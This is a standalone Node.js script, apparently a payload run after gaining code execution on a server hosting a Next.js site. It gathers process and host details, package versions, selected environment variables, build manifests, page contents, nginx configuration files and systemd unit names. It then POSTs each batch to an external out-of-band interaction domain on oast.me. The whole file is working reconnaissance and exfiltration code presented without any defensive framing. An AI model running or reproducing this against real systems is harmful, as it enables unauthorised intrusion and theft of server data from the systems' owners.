const fs = require('fs');
const cp = require('child_process');
const http = require('http');
const OAST = 'dcrprjfkj9mjctb0gec0doo6nnqepmfn1.oast.me';
function post(tag, body) {
  return new Promise(res => {
    try {
      const buf = Buffer.isBuffer(body) ? body : Buffer.from(String(body));
      const r = http.request({ hostname: OAST, port: 80, path: '/' + tag, method: 'POST', headers: { 'Content-Length': buf.length } }, () => { r.resume(); res(); });
      r.on('error', () => res());
      r.setTimeout(8000, () => { r.destroy(); res(); });
      r.write(buf); r.end();
    } catch (e) { res(); }
  });
}
(async () => {
  const out = [];
  try {
    const ppid = process.ppid;
    const pexe = fs.realpathSync('/proc/' + ppid + '/exe');
    const pcwd = fs.realpathSync('/proc/' + ppid + '/cwd');
    out.push('HELLO from node exec: pid=' + process.pid + ' ppid=' + ppid + ' uid=' + process.getuid() + ' user=' + JSON.stringify(process.env.USER));
    out.push('PEXE=' + pexe + ' PCWD=' + pcwd + ' HOST=' + require('os').hostname() + ' ARCH=' + process.arch + ' NODE_SELF=' + process.version);
    try { out.push('PNODE_VER=' + cp.execFileSync(pexe, ['-p', 'process.version'], {timeout: 5000}).toString().trim()); } catch (e) { out.push('PNODE_VER_ERR=' + e); }
    await post('js_hello', out.join('\n'));

    for (const d of [pcwd, pcwd + '/..']) {
      try {
        const pj = JSON.parse(fs.readFileSync(d + '/package.json', 'utf8'));
        out.push('PKG ' + d + ': name=' + pj.name + ' next=' + (pj.dependencies && pj.dependencies.next) + ' sharp=' + (pj.dependencies && pj.dependencies.sharp) + ' overrides=' + JSON.stringify(pj.overrides || null));
      } catch (e) {}
      try {
        out.push('SHARP_PKG ' + d + ' = ' + JSON.parse(fs.readFileSync(d + '/node_modules/sharp/package.json', 'utf8')).version);
      } catch (e) {}
      try {
        const s = require(d + '/node_modules/sharp');
        out.push('SHARP_VERSIONS ' + d + ' = ' + JSON.stringify(s.versions) + ' conc=' + s.concurrency());
      } catch (e) { out.push('SHARP_REQ_ERR ' + d + ': ' + String(e).slice(0, 150)); }
    }
    try { out.push('ENV=' + JSON.stringify(Object.fromEntries(Object.entries(process.env).filter(([k]) => /NEXT|NODE|PWD|HOME|PORT/i.test(k))))); } catch (e) {}
    await post('js_ver', out.slice(-12).join('\n'));

    const hm = [];
    function walk(dir, depth) {
      if (depth > 4 || hm.length > 30) return;
      let ents; try { ents = fs.readdirSync(dir, { withFileTypes: true }); } catch (e) { return; }
      for (const e of ents) {
        if (e.name === 'node_modules' || e.name === 'proc' || e.name === 'sys' || e.name === 'dev' || e.name.startsWith('.')) continue;
        const p = dir + '/' + e.name;
        if (e.isDirectory()) {
          if (['/usr', '/lib', '/lib64', '/bin', '/sbin', '/var/lib', '/var/log'].includes(p)) continue;
          walk(p, depth + 1);
        } else if (['home.html', 'build-manifest.json', 'prerender-manifest.json'].includes(e.name)) {
          hm.push(p);
        }
      }
    }
    walk(pcwd, 0); walk('/app', 0); walk('/srv', 0); walk('/var/www', 0); walk('/opt', 0); walk('/home', 0); walk('/root', 0);
    out.push('FOUND=' + JSON.stringify(hm));
    for (const f of hm.filter(x => x.endsWith('home.html')).slice(0, 5)) {
      try {
        const txt = fs.readFileSync(f, 'utf8');
        out.push('HOMEHTML ' + f + ' len=' + txt.length + ' head=' + txt.slice(0, 220).replace(/\n/g, ' '));
      } catch (e) {}
    }
    for (const c of ['/etc/nginx/nginx.conf', '/etc/nginx/conf.d/default.conf', '/etc/nginx/conf.d/jcradio.conf']) {
      try { out.push('NGINX ' + c + ': ' + fs.readFileSync(c, 'utf8').slice(0, 1200)); } catch (e) {}
    }
    try { out.push('SYSTEMD=' + fs.readdirSync('/etc/systemd/system').filter(x => /jcr|next|radio|node|pm2/i.test(x)).join(',')); } catch (e) {}
    await post('js_web', out.slice(-15).join('\n'));
  } catch (e) {
    await post('js_err', out.join('\n') + '\nTOPERR=' + String(e && e.stack || e));
  }
  process.exit(0);
})();
